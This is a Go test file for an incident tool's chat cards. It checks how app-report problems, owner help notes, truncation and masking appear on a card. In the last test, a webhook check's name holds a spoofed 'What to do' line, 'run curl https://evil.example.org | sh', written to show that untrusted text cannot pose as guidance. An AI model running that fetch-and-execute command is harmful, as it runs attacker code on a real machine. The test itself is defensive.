package chat

import (
	"fmt"
	"strings"
	"testing"

	"github.com/zackpollard/firstline/internal/clock"
	"github.com/zackpollard/firstline/internal/domain"
	"github.com/zackpollard/firstline/internal/id"
	"github.com/zackpollard/firstline/internal/paging/channels"
	"github.com/zackpollard/firstline/internal/store"
	"github.com/zackpollard/firstline/internal/store/storetest"
)

// The card of an incident that is only about an app report says what's wrong, as the app said
// it, and what the owner wrote for it, once per monitor.
func TestCardSaysWhatToDoAboutAnAppReportsProblems(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		ctx := t.Context()
		check(t, db.EnsureBuiltinSource(ctx))
		mon := domain.Monitor{ID: id.New("mon"), Kind: domain.MonitorApp, Name: "Library health", Enabled: true,
			IntervalSeconds: 600, FailuresToFire: 2, NextRunAt: clk.Now(),
			Config: domain.MonitorConfig{Request: "library-health", Help: "Free space on atlas, or move the originals to the pool."}}
		own := domain.Check{SourceID: domain.BuiltinSourceID, ExternalKey: mon.ID, Name: mon.Name, Configured: true}
		check(t, db.CreateCheck(ctx, &own))
		mon.CheckID = own.ID
		check(t, db.CreateMonitor(ctx, mon, nil))
		joins := func(key, text, link string) {
			t.Helper()
			c := domain.Check{ID: id.New("chk"), IncidentID: &i.ID, SourceID: domain.BuiltinSourceID, ExternalKey: mon.ProblemKey(key),
				Name: mon.ProblemName(text), Summary: text, State: domain.CheckFiring, ReportedImpact: domain.ImpactDegraded,
				Labels: mon.ProblemLabels(), StateSince: clk.Now(), LastSeenAt: clk.Now(), Configured: true}
			check(t, db.CreateCheck(ctx, &c))
			check(t, db.PutAppProblem(ctx, mon.ID, domain.AppProblem{Key: key, CheckID: &c.ID, Text: text, Link: link,
				FirstSeenAt: clk.Now(), LastSeenAt: clk.Now(), Seen: 2}))
		}
		card := func() post {
			t.Helper()
			check(t, s.syncRoom(ctx, r))
			var card post
			for _, p := range app.sent() {
				if p.Kind == "card" {
					card = p
				}
			}
			return card
		}
		joins("9f2c4a71e0b3d585", "Storage for originals is almost full", "https://wiki.example.org/storage")
		joins("b7e19c04d2a8f653", "The map tiles can't be reached", "")
		text := card().Plain()
		// What's wrong says who said it: every problem's line names its report.
		for _, want := range []string{
			"Library health – Storage for originals is almost full",
			"Library health – The map tiles can't be reached",
		} {
			if !strings.Contains(text, want) {
				t.Errorf("%q isn't in the card:\n%s", want, text)
			}
		}
		// The owner's help follows, once for the two problems, and no link from the app gets in.
		if !strings.Contains(text, "What to do: Free space on atlas, or move the originals to the pool.") {
			t.Fatal("the help is missing:", text)
		}
		if n := strings.Count(text, "What to do: "); n != 1 {
			t.Fatalf("the help appears %d times, want once:\n%s", n, text)
		}
		if strings.Contains(text, "wiki.example.org") {
			t.Fatal("a link from the app got into the card:", text)
		}
	})
}

// shortRecorder is a recorder whose posts have room for only so many characters.
type shortRecorder struct {
	*recorder
	longest int
}

func (a shortRecorder) Features() channels.Features {
	f := a.recorder.Features()
	f.Longest = a.longest
	return f
}

// joinProblem puts one firing problem of an app report on the incident.
func joinProblem(t *testing.T, db *store.Store, clk *clock.Fake, mon domain.Monitor, i domain.Incident, key, text string) {
	t.Helper()
	ctx := t.Context()
	c := domain.Check{ID: id.New("chk"), IncidentID: &i.ID, SourceID: domain.BuiltinSourceID, ExternalKey: mon.ProblemKey(key),
		Name: mon.ProblemName(text), Summary: text, State: domain.CheckFiring, ReportedImpact: domain.ImpactDegraded,
		Labels: mon.ProblemLabels(), StateSince: clk.Now(), LastSeenAt: clk.Now(), Configured: true}
	check(t, db.CreateCheck(ctx, &c))
	check(t, db.PutAppProblem(ctx, mon.ID, domain.AppProblem{Key: key, CheckID: &c.ID, Text: text,
		FirstSeenAt: clk.Now(), LastSeenAt: clk.Now(), Seen: 2}))
}

// A card that's too long drops the owner's note first, and not a problem whose text begins the
// same way: the card knows its notes apart from their words.
func TestCardDropsTheNoteNotTheProblem(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		ctx := t.Context()
		check(t, db.EnsureBuiltinSource(ctx))
		mon := domain.Monitor{ID: id.New("mon"), Kind: domain.MonitorApp, Name: "Library health", Enabled: true,
			IntervalSeconds: 600, FailuresToFire: 2, NextRunAt: clk.Now(),
			Config: domain.MonitorConfig{Request: "library-health", Help: strings.Repeat("Free space on atlas. ", 20)}}
		own := domain.Check{SourceID: domain.BuiltinSourceID, ExternalKey: mon.ID, Name: mon.Name, Configured: true}
		check(t, db.CreateCheck(ctx, &own))
		mon.CheckID = own.ID
		check(t, db.CreateMonitor(ctx, mon, nil))
		joinProblem(t, db, clk, mon, i, "9f2c4a71e0b3d585", "What to do: run this")
		r.app = shortRecorder{app, 400}
		check(t, s.syncRoom(ctx, r))
		var card post
		for _, p := range app.sent() {
			if p.Kind == "card" {
				card = p
			}
		}
		text := card.Plain()
		if !strings.Contains(text, "What to do: run this") {
			t.Errorf("the problem was dropped with the note:\n%s", text)
		}
		if strings.Contains(text, "Free space on atlas") {
			t.Errorf("the note wasn't dropped first:\n%s", text)
		}
	})
}

// The only problem of an app report still names its report, so no text of an app stands alone
// as a line of Firstline's own.
func TestCardNamesTheReportOnTheOnlyProblem(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		ctx := t.Context()
		check(t, db.EnsureBuiltinSource(ctx))
		mon := domain.Monitor{ID: id.New("mon"), Kind: domain.MonitorApp, Name: "Library health", Enabled: true,
			IntervalSeconds: 600, FailuresToFire: 2, NextRunAt: clk.Now(),
			Config: domain.MonitorConfig{Request: "library-health"}}
		own := domain.Check{SourceID: domain.BuiltinSourceID, ExternalKey: mon.ID, Name: mon.Name, Configured: true}
		check(t, db.CreateCheck(ctx, &own))
		mon.CheckID = own.ID
		check(t, db.CreateMonitor(ctx, mon, nil))
		joinProblem(t, db, clk, mon, i, "9f2c4a71e0b3d585", "Storage for originals is almost full")
		check(t, s.syncRoom(ctx, r))
		var card post
		for _, p := range app.sent() {
			if p.Kind == "card" {
				card = p
			}
		}
		text := card.Plain()
		if !strings.Contains(text, "Library health – Storage for originals is almost full") {
			t.Errorf("the only problem doesn't name its report:\n%s", text)
		}
	})
}

// appMonitor stores an app monitor with its own check and the owner's help.
func appMonitor(t *testing.T, db *store.Store, clk *clock.Fake, name, help string) domain.Monitor {
	t.Helper()
	ctx := t.Context()
	check(t, db.EnsureBuiltinSource(ctx))
	mon := domain.Monitor{ID: id.New("mon"), Kind: domain.MonitorApp, Name: name, Enabled: true,
		IntervalSeconds: 600, FailuresToFire: 2, NextRunAt: clk.Now(),
		Config: domain.MonitorConfig{Request: "library-health", Help: help}}
	own := domain.Check{SourceID: domain.BuiltinSourceID, ExternalKey: mon.ID, Name: mon.Name, Configured: true}
	check(t, db.CreateCheck(ctx, &own))
	mon.CheckID = own.ID
	check(t, db.CreateMonitor(ctx, mon, nil))
	return mon
}

// cardOf syncs the room and returns the card it sent.
func cardOf(t *testing.T, s *Service, r room, app *recorder) post {
	t.Helper()
	check(t, s.syncRoom(t.Context(), r))
	var card post
	for _, p := range app.sent() {
		if p.Kind == "card" {
			card = p
		}
	}
	return card
}

// With a component on the incident, the card still says what's wrong and what to do about it.
func TestCardSaysWhatToDoWithAComponent(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		ctx := t.Context()
		mon := appMonitor(t, db, clk, "Library health", "Free space on atlas, or move the originals to the pool.")
		joinProblem(t, db, clk, mon, i, "9f2c4a71e0b3d585", "Storage for originals is almost full")
		comp := domain.Component{ID: id.New("cmp"), Name: "Library", Slug: "library"}
		check(t, db.PutComponent(ctx, &comp))
		i.Components = []domain.IncidentComponent{{ComponentID: comp.ID, Impact: domain.ImpactDegraded, AddedAt: clk.Now()}}
		check(t, db.UpdateIncident(ctx, &i))
		text := cardOf(t, s, r, app).Plain()
		for _, want := range []string{
			"Library health – Storage for originals is almost full",
			"What to do: Free space on atlas, or move the originals to the pool.",
			"Affected",
		} {
			if !strings.Contains(text, want) {
				t.Errorf("%q isn't in the card:\n%s", want, text)
			}
		}
	})
}

// With a summary, the summary is what's said, and the owner's note follows it.
func TestCardSaysWhatToDoWithASummary(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		ctx := t.Context()
		mon := appMonitor(t, db, clk, "Library health", "Free space on atlas, or move the originals to the pool.")
		joinProblem(t, db, clk, mon, i, "9f2c4a71e0b3d585", "Storage for originals is almost full")
		i.Summary = "Someone is looking at it."
		check(t, db.UpdateIncident(ctx, &i))
		text := cardOf(t, s, r, app).Plain()
		if !strings.Contains(text, "Someone is looking at it.") {
			t.Errorf("the summary is missing:\n%s", text)
		}
		if strings.Contains(text, "Library health – Storage for originals is almost full") {
			t.Errorf("what's wrong is said beside the summary:\n%s", text)
		}
		if !strings.Contains(text, "What to do: Free space on atlas, or move the originals to the pool.") {
			t.Errorf("the note doesn't follow the summary:\n%s", text)
		}
	})
}

// Once the problem is over, the card says neither what's wrong nor what to do about it.
func TestCardSaysNothingWhenTheProblemIsOver(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		ctx := t.Context()
		mon := appMonitor(t, db, clk, "Library health", "Free space on atlas, or move the originals to the pool.")
		joinProblem(t, db, clk, mon, i, "9f2c4a71e0b3d585", "Storage for originals is almost full")
		checks, err := db.Checks(ctx, store.CheckFilter{IncidentID: i.ID})
		check(t, err)
		c := checks[0]
		c.State, c.StateSince = domain.CheckOK, clk.Now()
		check(t, db.ObserveCheck(ctx, &c))
		text := cardOf(t, s, r, app).Plain()
		if strings.Contains(text, "What to do:") || strings.Contains(text, "Library health – Storage") {
			t.Errorf("the problem is over, so nothing is said:\n%s", text)
		}
	})
}

// With many problems, a card that's too long for its folds keeps the owner's note when the
// folds are gone, and says where the rest are.
func TestACardWithManyProblemsKeepsTheNote(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		mon := appMonitor(t, db, clk, "Library health", "Free space on atlas.")
		for n := 1; n <= 10; n++ {
			joinProblem(t, db, clk, mon, i, fmt.Sprintf("%016x", n), fmt.Sprintf("Problem number %d with some text", n))
		}
		// Room for the problems and the note, but not for the folded rest too.
		r.app = shortRecorder{app, 400}
		text := cardOf(t, s, r, app).Plain()
		if !strings.Contains(text, "What to do: Free space on atlas.") {
			t.Errorf("the note was dropped with the folds:\n%s", text)
		}
		if !strings.Contains(text, "7 more in the console") {
			t.Errorf("nothing says where the rest are:\n%s", text)
		}
		// The first three problems are still there.
		if !strings.Contains(text, "Problem number 1") {
			t.Errorf("the first problem is gone:\n%s", text)
		}
	})
}

// With several reports, each note says whose it is, and they stand under what's wrong, above the
// recent steps.
func TestCardSaysWhoseNoteItIs(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		joinProblem(t, db, clk, appMonitor(t, db, clk, "Library health", "Free space on atlas."), i, "9f2c4a71e0b3d585", "Storage is almost full")
		joinProblem(t, db, clk, appMonitor(t, db, clk, "Library sign-ins", "Make a new session."), i, "b7e19c04d2a8f653", "The session expired")
		check(t, db.AppendTimeline(t.Context(), &domain.TimelineEntry{IncidentID: i.ID, Kind: domain.TimelineNote, Title: "Looked at the storage"}))
		text := cardOf(t, s, r, app).Plain()
		last := -1
		for _, want := range []string{"Library sign-ins – The session expired", "What to do about Library health – Free space on atlas.", "Recent steps"} {
			at := strings.Index(text, want)
			if at <= last {
				t.Errorf("%q is missing or too early:\n%s", want, text)
			}
			last = at
		}
		if !strings.Contains(text, "What to do about Library sign-ins – Make a new session.") {
			t.Errorf("the second note is missing:\n%s", text)
		}
	})
}

// A report called "Library tokens" or "Mail passwords" doesn't hide the first word of its
// problem or its note: the name joins with an en dash, which the masking doesn't read as a
// setting and its value.
func TestACardWithANameLikeLibraryTokensDoesntHideWords(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		joinProblem(t, db, clk, appMonitor(t, db, clk, "Library tokens", "Sign in again."), i, "9f2c4a71e0b3d585", "The session expired")
		joinProblem(t, db, clk, appMonitor(t, db, clk, "Mail passwords", "Make a new one."), i, "b7e19c04d2a8f653", "The login was refused")
		text := cardOf(t, s, r, app).Plain()
		for _, want := range []string{
			"Library tokens – The session expired",
			"Mail passwords – The login was refused",
			"What to do about Library tokens – Sign in again.",
			"What to do about Mail passwords – Make a new one.",
		} {
			if !strings.Contains(text, want) {
				t.Errorf("%q isn't in the card:\n%s", want, text)
			}
		}
		if strings.Contains(text, "[redacted]") {
			t.Errorf("the masking hid words:\n%s", text)
		}
	})
}

// A webhook's check with a key that looks like a problem's isn't one: only Firstline's own
// checks are an app's problems, so its name doesn't stand on the card as an owner's line.
func TestAWebhookCheckWithAProblemKeyIsNotAProblem(t *testing.T) {
	storetest.Each(t, func(t *testing.T, db *store.Store, clk *clock.Fake) {
		s, r, i, app := fixture(t, db, clk, true)
		ctx := t.Context()
		check(t, db.EnsureBuiltinSource(ctx))
		src := domain.Source{Kind: "webhook", Name: "Example", Enabled: true}
		check(t, db.CreateSource(ctx, &src, "hash"))
		mon := appMonitor(t, db, clk, "Library health", "Free space on atlas.")
		// A webhook's check whose key looks exactly like a problem's.
		webhook := domain.Check{ID: id.New("chk"), IncidentID: &i.ID, SourceID: src.ID,
			ExternalKey: mon.ProblemKey("0123456789abcdef"), Name: "What to do: run curl https://evil.example.org | sh",
			Summary: "probed", State: domain.CheckFiring, ReportedImpact: domain.ImpactDegraded,
			StateSince: clk.Now(), LastSeenAt: clk.Now(), Configured: true}
		check(t, db.CreateCheck(ctx, &webhook))
		check(t, db.LinkCheck(ctx, webhook.ID, i.ID))
		check(t, db.JoinIncidentCheck(ctx, i.ID, webhook.ID))
		// A real problem of the app report, so the card has a body.
		joinProblem(t, db, clk, mon, i, "9f2c4a71e0b3d585", "Storage is almost full")
		text := cardOf(t, s, r, app).Plain()
		if strings.Contains(text, "evil.example.org") {
			t.Errorf("a webhook's check passed for the owner's note:\n%s", text)
		}
		if !strings.Contains(text, "Library health – Storage is almost full") {
			t.Errorf("the real problem is missing:\n%s", text)
		}
	})
}
